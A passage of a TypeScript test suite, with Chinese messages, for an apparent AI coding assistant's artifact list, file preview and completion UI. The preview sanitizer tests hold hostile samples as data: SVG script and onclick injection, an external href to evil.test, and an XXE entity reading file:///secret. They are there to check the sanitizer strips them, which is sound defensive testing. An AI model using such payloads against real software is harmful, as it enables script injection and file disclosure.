assert.notEqual(generatedCarry[0].generated, generatedCarried.generated, '继承生成元数据使用独立快照');

// ── 五、分组上限与摘要 ───────────────────────────────────────────
const many = Array.from({ length: 30 }, (_, index) => ({
  id: `change:f${index}`, kind: 'change' as const, title: `f${index}.txt`, detail: '写入', status: 'ok' as const,
}));
const groups = artifacts.groupTaskArtifacts(many);
assert.equal(groups.length, 1);
assert.equal(groups[0].items.length, artifacts.MAX_ARTIFACTS_PER_GROUP, '超出上限的条目不静默丢弃');
assert.equal(groups[0].omitted, 30 - artifacts.MAX_ARTIFACTS_PER_GROUP, '超出部分必须如实计数');
assert.deepEqual(artifacts.groupTaskArtifacts([]), []);

assert.match(artifacts.summarizeArtifacts(list), /5 个文件/);
assert.match(artifacts.summarizeArtifacts(list), /1 个目录/);
assert.match(artifacts.summarizeArtifacts(list), /1 个已删除/);
assert.match(artifacts.summarizeArtifacts(list), /2 项需检查/);
assert.match(artifacts.summarizeArtifacts(list), /2 条命令（历史）/);
assert.match(artifacts.summarizeArtifacts(list), /2 项验证/);
assert.match(artifacts.summarizeArtifacts(list), /1 项未通过/);
assert.equal(artifacts.summarizeArtifacts([]), '本轮没有产生可归集的成果');

// ── 六、预览读取 ─────────────────────────────────────────────────
calls.length = 0;
response = { success: true, data: '<html><body><script>x()</script><p>ok</p></body></html>' };
const htmlLoad = await preview.loadPreview('dist/index.html', 'D:/repo');
assert.equal(htmlLoad.ok, true);
assert.equal(htmlLoad.kind, 'html');
assert(!htmlLoad.content!.includes('<script'), '预览内容不经过清洗不得返回');
assert(htmlLoad.content!.includes('Content-Security-Policy'), '预览内容必须带 CSP 外壳');
assert.deepEqual(htmlLoad.removed, ['<script> 元素']);
assert.deepEqual(calls.at(-1), { command: 'read_file', args: { path: 'dist/index.html', workspacePath: 'D:/repo' } }, '读取沿用原生工作区与执行模式参数');

response = { success: true, data: 'public class Sorts { }' };
const javaLoad = await preview.loadPreview('src/Sorts.java', 'D:/repo');
assert.equal(javaLoad.ok, true);
assert.equal(javaLoad.kind, 'text');
assert.equal(javaLoad.content, 'public class Sorts { }', '源码以纯文本读取，不执行');
assert.deepEqual(calls.at(-1), { command: 'read_file', args: { path: 'src/Sorts.java', workspacePath: 'D:/repo' } });

response = { success: true, data: '# 标题\n正文' };
const mdLoad = await preview.loadPreview('docs/README.md');
assert.equal(mdLoad.ok, true);
assert.equal(mdLoad.content, '# 标题\n正文', 'Markdown 原样返回，由渲染层处理');

const skipped = await preview.loadPreview('assets/tool.exe', 'D:/repo');
assert.equal(skipped.ok, false);
assert.match(skipped.reason!, /暂不支持预览 \.exe/);

const image = await preview.loadPreview('assets/logo.png');
assert.equal(image.ok, false);
assert.match(image.reason!, /工作区/, '二进制预览必须绑定工作区');
response = { kind: 'image', mime: 'image/png', size: 3, content: 'QUJD' };
const binary = await preview.loadPreview('assets/logo.png', 'D:/repo');
assert.equal(binary.ok, true); assert.equal(binary.content, 'data:image/png;base64,QUJD');
response = { kind: 'audio', mime: 'audio/mpeg', size: 3, content: 'QUJD' };
assert.equal((await preview.loadPreview('assets/eat.mp3', 'D:/repo')).kind, 'audio');
const generatedVideoBytes = Uint8Array.from([0, 0, 0, 16, 102, 116, 121, 112, 105, 115, 111, 109, 0, 0, 0, 0]);
const generatedVideoHash = [...new Uint8Array(await crypto.subtle.digest('SHA-256', generatedVideoBytes))].map(byte => byte.toString(16).padStart(2, '0')).join('');
const generatedVideo = { path: 'assets/clip.mp4', manifestPath: 'assets/clip.mp4.generation.json', kind: 'video' as const, bytes: generatedVideoBytes.length,
  sha256: generatedVideoHash, mime: 'video/mp4', endpointId: 'fixture', model: 'fixture-video', prompt: 'offline', costBasis: 'unknown' as const };
assert.equal(preview.isGeneratedVideoPreviewEligible(generatedVideo.path, generatedVideo), true);
assert.equal(preview.isGeneratedVideoPreviewEligible(generatedVideo.path, { ...generatedVideo, manifestPath: undefined }), true, '播放资格不依赖可编辑的生成清单');
assert.equal(preview.isGeneratedVideoPreviewEligible('assets/other.mp4', generatedVideo), false, '路径与生成记录不符时不开放预览');
response = { mime: 'video/mp4', size: generatedVideo.bytes, content: btoa(String.fromCharCode(...generatedVideoBytes)) };
const videoPreview = await preview.loadPreview(generatedVideo.path, 'D:/repo', generatedVideo);
assert.equal(videoPreview.ok, true); assert.equal(videoPreview.kind, 'video');
assert.deepEqual(calls.at(-1), { command: 'read_generated_video_preview', args: { path: generatedVideo.path, workspacePath: 'D:/repo',
  expectedMime: 'video/mp4', expectedSize: generatedVideo.bytes, expectedSha256: generatedVideoHash } });
assert.match(videoPreview.content!, /^blob:/, '仅本机播放器使用内存 Blob URL');
URL.revokeObjectURL(videoPreview.content!);
const alteredBytes = Uint8Array.from(generatedVideoBytes);
alteredBytes[8] ^= 1;
response = { mime: 'video/mp4', size: generatedVideo.bytes, content: btoa(String.fromCharCode(...alteredBytes)) };
const alteredVideo = await preview.loadPreview(generatedVideo.path, 'D:/repo', generatedVideo);
assert.equal(alteredVideo.ok, false); assert.match(alteredVideo.reason!, /SHA-256/, '字节变更在渲染端再次拒绝');
response = { success: true, data: '<svg xmlns="http://www.w3.org/2000/svg"><script>bad()</script><foreignObject><p>unsafe</p></foreignObject><use href="https://evil.test/a"/><path onclick="bad()" d="M0 0"/></svg>' };
const svgLoad = await preview.loadPreview('icon.svg', 'D:/repo');
assert.equal(svgLoad.ok, true); assert.equal(svgLoad.kind, 'image');
assert.match(svgLoad.notice!, /已移除 \d+ 处/);
assert.ok(svgLoad.html?.includes(preview.PREVIEW_CSP));
for (const forbidden of ['<script', '<foreignObject', 'https://evil', 'onclick']) assert.ok(!svgLoad.html?.includes(forbidden));
assert.throws(() => preview.sanitizePreviewSvg('<html>not svg</html>'), /根元素/);
const aggressive = preview.sanitizePreviewSvg('<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///secret">]><svg><style>@import "evil";</style><set attributeName="href" to="evil"/><image href="data:text/html,bad"/><path style="fill:url(https://evil)"></path></svg>');
for (const forbidden of ['DOCTYPE', 'ENTITY', '<style', '<set', 'href=', 'url(']) assert.ok(!aggressive.html.includes(forbidden));

response = { success: false, error: '文件不在授权工作区内' };
const denied = await preview.loadPreview('docs/notes.md', 'D:/repo');
assert.equal(denied.ok, false, '读取失败只降级预览，不抛异常打断对话');
assert.match(denied.reason!, /读取失败：文件不在授权工作区内/);

response = { success: false, error: '文件超过 2 MiB 读取上限' };
assert.match((await preview.loadPreview('data/out.json')).reason!, /2 MiB/);

response = { success: true, data: 'x'.repeat(preview.PREVIEW_TEXT_LIMIT + 1) };
const huge = await preview.loadPreview('data/big.json');
assert.equal(huge.ok, false);
assert.match(huge.reason!, /已跳过内嵌预览/, '超长内容明确跳过而不是截半展示');

// ── 七、成果入口与渐进展开 ───────────────────────────────────────
const react = await import('react');
const { createElement } = react;
(globalThis as any).React = react;
const { renderToStaticMarkup } = await import('react-dom/server');
const { registerHooks } = await import('node:module');
let expandDisclosures = false;
const disclosureModule = new URL('../components/CollapsibleDetails.tsx', import.meta.url).href;
Object.assign(globalThis, { __artifactTestExpandDisclosures: () => expandDisclosures });
const cssHook = registerHooks({
  resolve(specifier, context, nextResolve) {
    if (specifier === './CollapsibleDetails' && context.parentURL?.includes('/components/TaskArtifacts.tsx')) {
      return { url: 'artifact-test:controlled-disclosure', shortCircuit: true };
    }
    return nextResolve(specifier, context);
  },
  load(url, context, nextLoad) {
    if (url === 'artifact-test:controlled-disclosure') return { format: 'module', shortCircuit: true, source: `
      import { createElement } from ${JSON.stringify(new URL('../../node_modules/react/index.js', import.meta.url).href)};
      import { CollapsibleDetails as ActualDisclosure } from ${JSON.stringify(disclosureModule)};
      export function CollapsibleDetails(props) {
        return createElement(ActualDisclosure, { ...props,
          ...(globalThis.__artifactTestExpandDisclosures() ? { open: true } : {}) });
      }
    ` };
    if (url.endsWith('.css')) return { format: 'module', source: '', shortCircuit: true };
    return nextLoad(url, context);
  },
});
const { TaskArtifacts } = await import('../components/TaskArtifacts');
cssHook.deregister();
type TaskArtifactsProps = Parameters<typeof TaskArtifacts>[0];
const expandedMarkup = new Map<string, string>();
const renderArtifacts = (props: TaskArtifactsProps) => {
  expandDisclosures = false;
  const markup = renderToStaticMarkup(createElement(TaskArtifacts, props));
  try {
    // SSR不运行点击。仅控制真实Disclosure的公开open属性，分别验证默认折叠和展开后原内容。
    expandDisclosures = true;
    expandedMarkup.set(markup, renderToStaticMarkup(createElement(TaskArtifacts, props)));
  } finally { expandDisclosures = false; }
  return markup;
};
const detailsSection = (markup: string, className: string) => {
  const pattern = new RegExp(`<details\\b(?=[^>]*\\bclass="[^"]*\\b${className}\\b[^"]*")([^>]*)>([\\s\\S]*?)</details>`);
  const match = markup.match(pattern);
  assert.ok(match, `应保留 ${className} 的可展开内容`);
  const expanded = expandedMarkup.get(markup)?.match(pattern);
  assert.ok(expanded, `应能通过真实Disclosure展开 ${className}`);
  return { open: /\bopen(?:=|\s|$)/.test(match[1]), content: expanded[2], initialContent: match[2] };
};
const completionActions = {
  disabled: false, undoDisabled: true, undoReason: '本轮没有可撤销记录',
  onUndo: () => {}, onContinue: () => {},
};
const quietArtifacts: NonNullable<TaskArtifactsProps['artifacts']> = [
  { id: 'change:main', kind: 'change', path: 'src/main.ts', title: 'src/main.ts', status: 'ok', preview: 'text' },
  { id: 'directory:generated', kind: 'directory', path: 'src/generated', title: 'src/generated', status: 'ok' },
  { id: 'deletion:old', kind: 'deletion', path: 'src/old.ts', title: 'src/old.ts', status: 'ok' },
];
const commandFilesMarkup = renderArtifacts({ artifacts: commandArtifacts, workspacePath: 'D:/repo', completion: completionActions });
assert.match(commandFilesMarkup, /文件：command.mjs/);
assert.match(commandFilesMarkup, /预览 command.mjs/);
assert.match(commandFilesMarkup, /命令后检测为已删除/);
assert.doesNotMatch(commandFilesMarkup, /<button[^>]*disabled=""[^>]*>打开看看<\/button>/, '已检测普通文件复用成果打开入口');
const partialMarkup = renderArtifacts({ artifacts: artifacts.collectTaskArtifacts({ ...continuedSource, activity: partialCommand }), workspacePath: 'D:/repo', completion: completionActions });
assert.match(partialMarkup, /<button[^>]*disabled=""[^>]*>打开看看<\/button>/);
assert.equal(detailsSection(partialMarkup, 'task-artifacts-details').open, true, '扫描未完成提示保持展开');
const batchMarkup = renderArtifacts({ artifacts: batchArtifacts, workspacePath: 'D:/repo', completion: completionActions });
assert.match(batchMarkup, /文件：index.html/);
assert.match(detailsSection(batchMarkup, 'task-artifacts-details').content, /预览 sort.mjs/);
assert.match(detailsSection(batchMarkup, 'task-artifacts-details').content, /批量替换/);
assert.doesNotMatch(batchMarkup, /<button[^>]*disabled=""[^>]*>打开看看<\/button>/, '批量文件复用成果打开入口');
assert.match(renderArtifacts({ artifacts: recoveryArtifacts, workspacePath: 'D:/repo', completion: completionActions }), /<button[^>]*disabled=""[^>]*>打开看看<\/button>/, '恢复冲突不能提供成功文件入口');
const carriedMarkup = renderArtifacts({ artifacts: checkedArtifacts, workspacePath: 'D:/repo', completion: completionActions });
assert.doesNotMatch(carriedMarkup, /<button[^>]*disabled=""[^>]*>打开看看<\/button>/, '只检查后最新成果入口仍可用');
assert.match(carriedMarkup, /文件：sort.mjs/);
assert.match(detailsSection(carriedMarkup, 'task-artifacts-details').content, /沿用原任务成果 · 本轮未重新写入/);
assert.match(carriedMarkup, /选择其他应用/);
assert.match(carriedMarkup, /在文件夹中显示/);
const deletedMarkup = renderArtifacts({ artifacts: artifacts.collectTaskArtifacts({ ...continuedSource, activity: localActivity('delete_file', 'completed') }), workspacePath: 'D:/repo', completion: completionActions });
assert.match(deletedMarkup, /<button[^>]*disabled=""[^>]*>打开看看<\/button>/);
assert.match(deletedMarkup, /已删除/);
const quietMarkup = renderArtifacts({ artifacts: quietArtifacts, completion: completionActions });
const quietDetails = detailsSection(quietMarkup, 'task-artifacts-details');
assert.equal(quietDetails.open, false, '成功的文件/目录/删除操作默认收进成果细节');
assert.doesNotMatch(quietDetails.initialContent, /data-kind=|artifact-preview-btn/, '按需挂载：折叠时不预先渲染文件操作');
assert.match(detailsSection(renderArtifacts({ artifacts: quietArtifacts, expandFiles: true }), 'task-artifacts-details').initialContent, /预览 src\/main.ts/, '公开展开属性仍挂载真实文件内容');
for (const kind of ['change', 'directory', 'deletion']) {
  assert.ok(quietDetails.content.includes(`data-kind="${kind}"`), `${kind} 操作保留在细节内`);
}
assert.ok(quietDetails.content.includes('src/main.ts'), '折叠后仍保留真实文件路径');
assert.ok(quietDetails.content.includes('预览 src/main.ts'), '折叠后仍保留文件预览入口');
assert.match(quietMarkup, /<button[^>]*class="btn task-artifacts-open-primary"[^>]*>打开看看<\/button>/);
assert.match(quietMarkup, /lucide-file-text/, '成果标题沿用当前 Lucide 中性文档图标');
assert.doesNotMatch(quietMarkup, /lucide-check/, '未验证的成果入口不使用成功勾选图标');
assert.match(quietMarkup, /<button[^>]*disabled=""[^>]*>撤销这次修改<\/button>/, '沿用撤销禁用条件');
assert.doesNotMatch(quietMarkup, /<button[^>]*disabled=""[^>]*>打开看看<\/button>/, '有文件时主要成果入口可用');
for (const status of ['failed', 'pending'] as const) {
  const issueMarkup = renderArtifacts({ artifacts: [...quietArtifacts,
    { id: `attempt:${status}`, kind: 'attempt', path: 'src/locked.ts', title: 'src/locked.ts', status, detail: '写入尚未完成' },
  ] });
  const issueDetails = detailsSection(issueMarkup, 'task-artifacts-details');
  assert.equal(issueDetails.open, true, `${status} 操作必须默认展开`);
  assert.ok(issueDetails.content.includes('data-kind="attempt"'), '未完成/失败项不丢失');
  assert.ok(issueDetails.content.includes(status === 'pending' ? '未完成' : '需检查'));
}
const omittedIssueMarkup = renderArtifacts({ artifacts: [...many,
  { id: 'change:failed-after-limit', kind: 'change', title: 'failed-after-limit.txt', status: 'failed' },
] });
assert.equal(detailsSection(omittedIssueMarkup, 'task-artifacts-details').open, true, '超出分组展示上限的问题项也必须触发展开');
assert.ok(omittedIssueMarkup.includes('变更文件（31 项，1 项需检查）'), '成果计数包含省略条目，且明确提示隐藏的问题数');
assert.ok(omittedIssueMarkup.includes('项未展示'), '继续如实展示省略项计数');
const disabledMarkup = renderArtifacts({ artifacts: quietArtifacts, completion: { ...completionActions, disabled: true } });
assert.match(disabledMarkup, /<button[^>]*disabled=""[^>]*>打开看看<\/button>/, '运行中保留打开禁用条件');
const emptyMarkup = renderArtifacts({ completion: completionActions });
assert.match(emptyMarkup, /<button[^>]*disabled=""[^>]*>打开看看<\/button>/, '没有文件或有效预览地址时禁用打开');
const undoAvailableMarkup = renderArtifacts({ artifacts: quietArtifacts, completion: { ...completionActions, undoDisabled: false } });
assert.doesNotMatch(undoAvailableMarkup, /<button[^>]*disabled=""[^>]*>撤销这次修改<\/button>/, '撤销入口只沿用 undoDisabled');

const { startProcess, liveProcessHandle } = await import('../api/processes');
(await import('./persistent-kv-fixture')).installPersistentKvFixture();
const previousResponse = response;
response = { id: 'artifact-preview', pid: 171, running: true, exit_code: null, stdout: '', stderr: '', pty: false, rows: null, cols: null };
await startProcess('fixture', [], undefined, false, undefined, undefined, 'D:/fixture');
response = previousResponse;
const previewProcess = { handle: liveProcessHandle('artifact-preview')!, workspace: 'D:/fixture' };
const webArtifact: NonNullable<TaskArtifactsProps['artifacts']>[number] = {
  id: 'change:web', kind: 'change', path: 'index.html', title: 'index.html', status: 'ok', preview: 'html',
};
const webCompletion = { ...completionActions, onPreparePreview: () => {} };
const webMarkup = renderArtifacts({ artifacts: [webArtifact], completion: webCompletion });
assert.match(webMarkup, /尚未取得本轮网页的运行地址/);
assert.match(webMarkup, /预览只能查看静态布局/);
assert.match(webMarkup, /<button[^>]*>准备运行网页<\/button>/);
assert.doesNotMatch(webMarkup, /检查 Node\.js/, '静态HTML预览不需要提示Node.js');
assert.doesNotMatch(webMarkup, /<button[^>]*disabled=""[^>]*>准备运行网页<\/button>/);
assert.ok(!detailsSection(webMarkup, 'task-artifacts-details').content.includes('准备运行网页'), '运行引导不能藏在成果细节里');
for (const props of [
  { ...webCompletion, disabled: true },
  { ...webCompletion, previewReason: '请先发送或清空输入框中的内容、附件和引用。' },
]) assert.match(renderArtifacts({ artifacts: [webArtifact], completion: props }), /<button[^>]*disabled=""[^>]*>准备运行网页<\/button>/);
assert.match(renderArtifacts({ artifacts: [webArtifact], completion: { ...webCompletion, previewReason: '请先切回这轮任务的项目文件夹。' } }), /请先切回这轮任务的项目文件夹。/);
for (const props of [
  { artifacts: [webArtifact], workspacePath: 'D:/fixture', completion: { ...webCompletion, previewUrl: 'http://127.0.0.1:5173/', previewProcess } },
  { artifacts: quietArtifacts, completion: webCompletion },
  { artifacts: [{ ...webArtifact, status: 'failed' as const }], completion: webCompletion },
]) assert.doesNotMatch(renderArtifacts(props), /准备运行网页|尚未取得本轮网页的运行地址/);
assert.doesNotMatch(renderArtifacts({ artifacts: [webArtifact], completion: completionActions }), /准备运行网页/, '没有回调时不显示空操作按钮');
assert.match(renderArtifacts({ artifacts: [webArtifact], completion: { ...webCompletion, previewUrl: 'http://192.168.1.5:5173/' } }), /准备运行网页/, '非本机地址不能隐藏运行引导');

const stoppedWebMarkup = renderArtifacts({ artifacts: [webArtifact], completion: { ...webCompletion, previewStopped: true, previewUrl: 'http://127.0.0.1:5173/' } });
assert.match(stoppedWebMarkup, /网页预览已停止。可以准备重新运行，原项目文件和检查结果仍保留/);
assert.match(stoppedWebMarkup, /<button[^>]*>准备运行网页<\/button>/);
assert.doesNotMatch(stoppedWebMarkup, /尚未取得本轮网页的运行地址/);
assert.ok(stoppedWebMarkup.indexOf('网页预览已停止') < stoppedWebMarkup.indexOf('<details'), '退出说明必须常显');
assert.match(stoppedWebMarkup, /文件：index.html/);
assert.match(renderArtifacts({ completion: { ...webCompletion, previewStopped: true } }), /准备运行网页/, '没有HTML文件的开发服务器也保留恢复入口');
assert.match(renderArtifacts({ artifacts: [webArtifact], completion: { ...webCompletion, previewStopped: true, previewReason: '请先清空草稿' } }), /<button[^>]*disabled=""[^>]*>准备运行网页<\/button>/);
assert.doesNotMatch(renderArtifacts({ completion: { ...completionActions, previewStopped: true } }), /准备运行网页/, '无回调不显示空操作');

const scriptCompletion = { ...completionActions, onPrepareScript: () => {} };
const scriptArtifact: NonNullable<TaskArtifactsProps['artifacts']>[number] = {
  id: 'change:script', kind: 'change', path: 'tools/rename.py', title: 'tools/rename.py', status: 'ok', preview: 'text',
};
const scriptMarkup = renderArtifacts({ artifacts: [scriptArtifact], completion: scriptCompletion });
assert.doesNotMatch(scriptMarkup, /检查 Node\.js/, '普通脚本继续使用原环境检查入口');
assert.match(scriptMarkup, /aria-label="脚本运行提示"/);
assert.match(scriptMarkup, /不会在这里自动运行/);
assert.match(scriptMarkup, /启动成功不等于检查通过/);
assert.match(scriptMarkup, /<button[^>]*>准备运行脚本<\/button>/);
assert.doesNotMatch(scriptMarkup, /<button[^>]*disabled=""[^>]*>准备运行脚本<\/button>/);
assert.ok(scriptMarkup.indexOf('准备运行脚本') < scriptMarkup.indexOf('<details'), '脚本准备入口常显，不依赖先检查运行环境');
for (const path of ['main.pyw', 'sort.js', 'sort.mjs', 'sort.cjs']) {
  assert.match(renderArtifacts({ artifacts: [{ ...scriptArtifact, path }], completion: scriptCompletion }), /准备运行脚本/);
}
for (const patch of [{ disabled: true }, { scriptReason: '请先发送或清空输入框中的内容、附件和引用。' }]) {
  assert.match(renderArtifacts({ artifacts: [scriptArtifact], completion: { ...scriptCompletion, ...patch } }), /<button[^>]*disabled=""[^>]*>准备运行脚本<\/button>/);
}
assert.match(renderArtifacts({ artifacts: [scriptArtifact], completion: { ...scriptCompletion, scriptReason: '请先切回这轮任务的项目文件夹。' } }), /请先切回这轮任务的项目文件夹。/);
for (const artifacts of [[], [webArtifact, scriptArtifact], [{ ...scriptArtifact, status: 'failed' as const }],
  [{ ...scriptArtifact, status: 'pending' as const }], [{ ...scriptArtifact, kind: 'deletion' as const }],
  [{ ...scriptArtifact, kind: 'directory' as const }], [{ ...scriptArtifact, detail: '删除文件' }],
  [{ ...scriptArtifact, path: 'run.sh' }], [{ ...scriptArtifact, path: 'sort.ts' }]]) {
  assert.doesNotMatch(renderArtifacts({ artifacts, completion: scriptCompletion }), /准备运行脚本|脚本运行提示/);
}
assert.doesNotMatch(renderArtifacts({ artifacts: [scriptArtifact], workspacePath: 'D:/fixture', completion: { ...scriptCompletion, previewUrl: 'http://127.0.0.1:5173/', previewProcess } }), /准备运行脚本|脚本运行提示/);
assert.doesNotMatch(renderArtifacts({ artifacts: [scriptArtifact], completion: completionActions }), /准备运行脚本/, '没有回调不提供空操作');
assert.doesNotMatch(renderArtifacts({ artifacts: [scriptArtifact] }), /准备运行脚本|脚本运行提示/, '无最终任务身份不提供准备操作');

const deliveryCompletion = { ...completionActions, deliveryMissing: true, onPrepareDelivery: () => {} };
const missingMarkup = renderArtifacts({ completion: deliveryCompletion });
assert.match(missingMarkup, /还没有确认满足当前要求的文件变更/);
assert.match(missingMarkup, /<button[^>]*>准备补交成果<\/button>/);
assert.doesNotMatch(missingMarkup, /<button[^>]*disabled=""[^>]*>准备补交成果<\/button>/);
assert.match(missingMarkup, /<button[^>]*disabled=""[^>]*>打开看看<\/button>/);
const missingWithIssues = renderArtifacts({ artifacts: [...quietArtifacts, ...of('verification')], completion: deliveryCompletion });
assert.ok(missingWithIssues.indexOf('准备补交成果') < missingWithIssues.indexOf('<details'), '补交提示常显，不藏在成果细节里');
assert.ok(missingWithIssues.includes('未通过'), '补交提示不隐藏已有检查失败');
assert.ok(detailsSection(missingWithIssues, 'task-artifacts-details').content.includes('src/main.ts'), '展开后保留可查看的实际文件记录');
for (const props of [
  { ...deliveryCompletion, disabled: true },
  { ...deliveryCompletion, deliveryReason: '请先发送或清空输入框中的内容、附件和引用。' },
]) assert.match(renderArtifacts({ completion: props }), /<button[^>]*disabled=""[^>]*>准备补交成果<\/button>/);
assert.match(renderArtifacts({ completion: { ...deliveryCompletion, deliveryReason: '请先切回这轮任务的项目文件夹。' } }), /请先切回这轮任务的项目文件夹。/);
for (const deliveryMissing of [false, undefined]) {
  assert.doesNotMatch(renderArtifacts({ completion: { ...deliveryCompletion, deliveryMissing } }), /准备补交成果|还没有确认满足当前要求的文件变更/, '不从成果列表为空推断尚未交付');
}
assert.doesNotMatch(renderArtifacts({ completion: { ...completionActions, deliveryMissing: true } }), /准备补交成果/, '没有回调时不显示空操作按钮');

for (const interruption of ['execution-limit', 'stalled', 'command-failed', 'edit-failed', 'steps-incomplete', 'summary-failed'] as const) {
  const resumeCompletion = { ...completionActions, interruption, onPrepareResume: () => {} };
  const markup = renderArtifacts({ artifacts: quietArtifacts, completion: resumeCompletion,
    children: createElement('p', null, '验证通过') });
  assert.match(markup, interruption === 'command-failed' ? /指令执行失败.*不等同于整个任务失败/ : /任务还未完成/);
  const label = interruption === 'summary-failed' ? '准备补充说明' : '准备继续原任务';
  assert.match(markup, new RegExp(`<button[^>]*>${label}</button>`));
  if (interruption === 'summary-failed') {
    assert.match(markup, /最终说明未生成/);
    assert.doesNotMatch(markup, /准备继续原任务/);
  }
  assert.ok(markup.indexOf(label) < markup.indexOf('<details'), '未完成提示和入口必须常显');
  assert.ok(markup.includes('验证通过'), '原检查通过证据仍然保留');
  assert.ok(detailsSection(markup, 'task-artifacts-details').content.includes('src/main.ts'), '展开后保留已有成果');
  for (const patch of [{ disabled: true }, { resumeReason: '请先切回这轮任务的项目文件夹。' }]) {
    assert.match(renderArtifacts({ completion: { ...resumeCompletion, ...patch } }),
      new RegExp(`<button[^>]*disabled=""[^>]*>${label}</button>`));
  }
}
const resumeWithReason = renderArtifacts({ completion: { ...completionActions, interruption: 'command-failed', onPrepareResume() {}, resumeReason: '请先发送或清空输入框中的内容、附件和引用。' } });
assert.match(resumeWithReason, /请先发送或清空输入框中的内容、附件和引用。/);
assert.doesNotMatch(renderArtifacts({ completion: { ...completionActions, onPrepareResume() {} } }), /准备继续原任务|任务未完成提示/, '不从正文或缺少文件推断执行中断');
assert.doesNotMatch(renderArtifacts({ completion: { ...completionActions, interruption: 'execution-limit' } }), /准备继续原任务/, '没有回调时不显示空按钮');
assert.match(renderArtifacts({ completion: { ...completionActions, interruption: 'execution-limit' } }), /本轮执行次数已用完/, '执行次数限制不冒充余额不足');

// children 常含 metrics，必须由明确 prop 指示是否已渲染验证证据。
for (const hasVerificationEvidence of [undefined, false]) {
  const metricsMarkup = renderArtifacts({ artifacts: of('verification'), hasVerificationEvidence,
    children: createElement('span', { className: 'test-metrics' }, '耗时 1 秒'),
  });
  assert.ok(metricsMarkup.includes('task-artifacts-verification'), '仅有 metrics 的 children 不能隐藏验证结果');
  assert.ok(metricsMarkup.includes('耗时 1 秒'), 'metrics 仍正常显示');
  assert.ok(metricsMarkup.includes('未通过'), '失败验证默认显露');
}
const evidenceMarkup = renderArtifacts({ artifacts: of('verification'), hasVerificationEvidence: true,
  children: createElement('div', { className: 'test-verification-evidence' }, '子级验证证据：未通过'),
});
assert.ok(!evidenceMarkup.includes('task-artifacts-verification'), '显式标明已渲染证据后，不再重复整组验证结果');
assert.ok(evidenceMarkup.includes('子级验证证据：未通过'), '仍保留子级验证证据');

const commandMarkup = renderArtifacts({ artifacts: of('command') });
const commandHistory = detailsSection(commandMarkup, 'task-history');
assert.equal(commandHistory.open, false, '命令历史默认折叠');
assert.ok(commandHistory.content.includes('历史失败 1 次'), '最终成功后的历史失败信息仍可展开查看');
assert.ok(commandHistory.content.includes('最终退出码 0'), '保留真实最终退出码');
assert.ok(commandHistory.content.includes('1 条含失败'), '折叠摘要显露历史失败线索');
const failedCommandMarkup = renderArtifacts({ artifacts: [
  { id: 'command:failed', kind: 'command', title: 'npm test', status: 'failed', detail: '最终退出码 1' },
] });
const failedHistory = detailsSection(failedCommandMarkup, 'task-history');
assert.equal(failedHistory.open, false, '失败命令历史仍默认折叠');
assert.ok(failedHistory.content.includes('1 条含失败'));
assert.ok(failedHistory.content.includes('最终退出码 1'), '折叠不删除失败证据');
const pendingCommandMarkup = renderArtifacts({ artifacts: [
  { id: 'command:pending', kind: 'command', title: 'npm test', status: 'pending' },
] });
const pendingHistory = detailsSection(pendingCommandMarkup, 'task-history');
assert.equal(pendingHistory.open, false, '未完成命令历史仍默认折叠');
assert.ok(pendingHistory.content.includes('1 条未完成'));
assert.ok(!pendingHistory.content.includes('条含失败'), '未完成命令不误报为失败');

console.log('任务成果与结果预览：归集/清洗/权限降级、成果入口、问题展开、验证去重、折叠历史通过');
